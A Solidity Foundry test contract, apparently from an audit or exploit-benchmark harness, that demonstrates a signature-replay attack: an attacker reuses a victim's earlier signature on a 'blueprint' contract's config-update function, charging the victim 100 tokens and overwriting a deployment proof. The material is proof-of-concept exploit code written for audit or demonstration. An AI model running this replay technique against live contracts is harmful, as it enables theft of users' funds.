// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_112_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        address alice = vm.addr(0xA11CE);
        address bob = address(0xB0B);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        _setupPayment();
        _fundAlice(alice);

        bytes32 pid = keccak256("replay-project");
        bytes32 reqID = _createAgent(alice, pid);

        _submitProof(workerAddress, pid, reqID, "proof1");
        bytes memory sig1 = _sign(pid, "config1");
        _updateWithSig(alice, pid, reqID, "config1", sig1);
        _submitProof(workerAddress, pid, reqID, "proof2");

        bytes memory sig2 = _sign(pid, "config2");
        _updateWithSig(alice, pid, reqID, "config2", sig2);
        _submitProof(workerAddress, pid, reqID, "proof3");

        uint256 balBefore = mockToken.balanceOf(alice);
        _updateWithSig(bob, pid, reqID, "config1", sig1);
        uint256 balAfter = mockToken.balanceOf(alice);
        assertEq(balBefore - balAfter, 100e18, "replay did not charge victim");

        _submitProof(workerAddress, pid, reqID, "proof1");
        assertEq(blueprint.getDeploymentProof(reqID), "proof1", "proof not overwritten");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundAlice(address alice) private {
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(address alice, bytes32 pid) private returns (bytes32) {
        vm.prank(alice);
        return blueprint.createAgentWithToken(pid, "proposal", workerAddress, "server", address(mockToken));
    }

    function _submitProof(address worker, bytes32 pid, bytes32 reqID, string memory proof) private {
        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, reqID, proof);
    }

    function _sign(bytes32 pid, string memory config) private view returns (bytes memory) {
        (bytes memory sig, ) = generateSignature(pid, config, "app.crestal.network");
        return sig;
    }

    function _updateWithSig(address caller, bytes32 pid, bytes32 reqID, string memory config, bytes memory sig) private {
        vm.prank(caller);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqID, config, sig);
    }
}
